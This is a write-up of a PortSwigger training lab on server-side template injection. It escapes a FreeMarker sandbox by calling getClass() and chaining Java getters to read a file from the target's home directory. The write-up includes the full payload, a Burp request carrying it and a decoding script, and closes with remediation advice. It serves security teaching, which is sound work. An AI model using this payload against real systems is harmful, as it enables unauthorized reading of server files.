# Lab 6 — Server-Side Template Injection in a Sandboxed Environment

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Difficulty** | EXPERT |
| **Template engine** | FreeMarker (Java) |
| **Root cause** | A poorly implemented FreeMarker sandbox: dangerous built-ins are restricted, but method invocation on template objects (like `product`) is still allowed — `getClass()` opens the entire Java object graph |
| **Goal** | Escape the sandbox, read `my_password.txt` from Carlos's home directory, submit the contents |
| **Credentials** | `content-manager:C0nt3ntM4n4g3r` |
| **Injection point** | Product description template editor |

> The teaching point: a template sandbox that blocks `?new()` and other obvious built-ins can still be defeated if **any object in the context exposes its methods**. `getClass()` is the master key — from a `Class` object you can reach the whole Java runtime.

---

## 1. Methodology

```
Detect  →  Confirm method invocation  →  Explore the object graph (JavaDoc)  →  Build a file-read chain  →  Decode output
```

---

## 2. Detect the injection

1. Log in as `content-manager:C0nt3ntM4n4g3r`.
2. Edit a product description template. Notice you have access to the **`product`** object in the context.
3. The template is FreeMarker (`${...}` expressions), and dangerous built-ins like `?new()` are blocked by the sandbox.

---

## 3. Confirm method invocation

The sandbox still permits calling **methods on objects**. The `Object` class's methods are available on every object, so test:

```ftl
${product.getClass()}
```

Save and view the product page. If the class name is printed, method invocation works — the sandbox is defeated in principle.

> `getClass()` is inherited from `java.lang.Object` and returns a `java.lang.Class` instance. From a `Class` object you can navigate the entire Java runtime.

---

## 4. Explore the object graph

Consult the JavaDoc for `java.lang.Object` and `java.lang.Class` to find a chain of getters that reaches something with file-reading capability. The lab's intended chain:

```
product.getClass()                    → java.lang.Class
        .getProtectionDomain()        → java.security.ProtectionDomain
        .getCodeSource()              → java.security.CodeSource
        .getLocation()                → java.net.URL  (where the app's classes live)
        .toURI()                      → java.net.URI
        .resolve('/home/carlos/my_password.txt')   → URI pointing at the target file
        .toURL()                      → java.net.URL
        .openStream()                 → java.io.InputStream
        .readAllBytes()               → byte[]
        ?join(" ")                    → FreeMarker sequence → decimal byte values
```

Key ideas:

- **`ProtectionDomain` → `CodeSource` → `getLocation()`** gives you a base URL for the application's codebase — a URL object you can manipulate.
- **`URI.resolve(...)`** resolves an absolute path against that base, letting you point at **any file** (`/home/carlos/my_password.txt`).
- **`openStream().readAllBytes()`** reads the file contents.
- **`?join(" ")`** renders the byte array as space-separated decimal values (ASCII code points).

---

## 5. Exploit — final payload

```ftl
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

1. Put this in the product template and save.
2. View the product page. The output is a string of decimal ASCII code points, e.g.:

```
115 101 99 114 101 116 ...
```

3. Convert the decimal values to ASCII:

```python
codes = "115 101 99 114 101 116 ..."   # paste the output
print("".join(chr(int(c)) for c in codes.split()))
```

4. Click **Submit solution** and paste the decoded string → lab solved.

---

## 6. Automation (Burp workflow)

1. Proxy through Burp, log in as `content-manager`, open a product template, click **Save** once.
2. In **Proxy → HTTP history**, find the save request and send it to **Repeater**.
3. Replace the template body with the payload (URL-encoded):

```http
POST /admin/edit/template HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION
Content-Type: application/x-www-form-urlencoded

template=%24%7Bproduct.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('%2Fhome%2Fcarlos%2Fmy_password.txt').toURL().openStream().readAllBytes()%3Fjoin(%22%20%22)%7D
```

4. Browse to the product page, copy the decimal output, decode it with the Python snippet above.

> Capture the real save request from your own HTTP history — the exact path/parameter name may differ by deployment.

---

## 7. Why the sandbox failed

A robust FreeMarker sandbox would restrict:

- `?new()` / `?api` — instantiating arbitrary classes
- Access to `Class`, `ClassLoader`, `Runtime`, reflection APIs
- Which objects are exposed in the template context

This lab's sandbox blocked the obvious built-ins but still allowed **arbitrary method calls** on the `product` object. Once `getClass()` is reachable:

- Every `public` method on every object in the reachable graph becomes callable.
- `ProtectionDomain`/`CodeSource` provide legitimate-looking APIs that just happen to enable **arbitrary file reads** via URL/URI resolution.
- The app's own classes become a **gadget library** — no dangerous built-in required.

```java
// What the payload effectively does
new File("/home/carlos/my_password.txt")  // reached via URL/URI, then read fully
```

---

## 8. Remediation (defensive takeaway)

- **Use a proper FreeMarker sandbox**: a `TemplateClassResolver` whitelist (e.g. `TemplateClassResolver.SAFER_RESOLVER` or a custom allow-list) and `setAPIBuiltinEnabled(false)`.
- **Never expose rich domain objects** to user-editable templates — pass plain DTOs with only the getters the template needs, and consider read-only wrappers.
- **Disable/limit method invocation** on template objects where the engine allows it; block `getClass()`, `getClassLoader()`, reflection, and `Runtime`.
- Keep the template engine and its dependencies patched, and audit the context for every template that untrusted users can edit.
- Treat any user-editable template as **code execution by design** — sandbox it as you would a plugin system.

---

## 9. General takeaway

> Sandboxes fail when they filter *syntax* but not *capabilities*. If an attacker can call a method on any object, they can usually reach `getClass()` — and from there, the whole runtime. The fix is to control **what objects exist in the context**, not just which template directives are allowed.
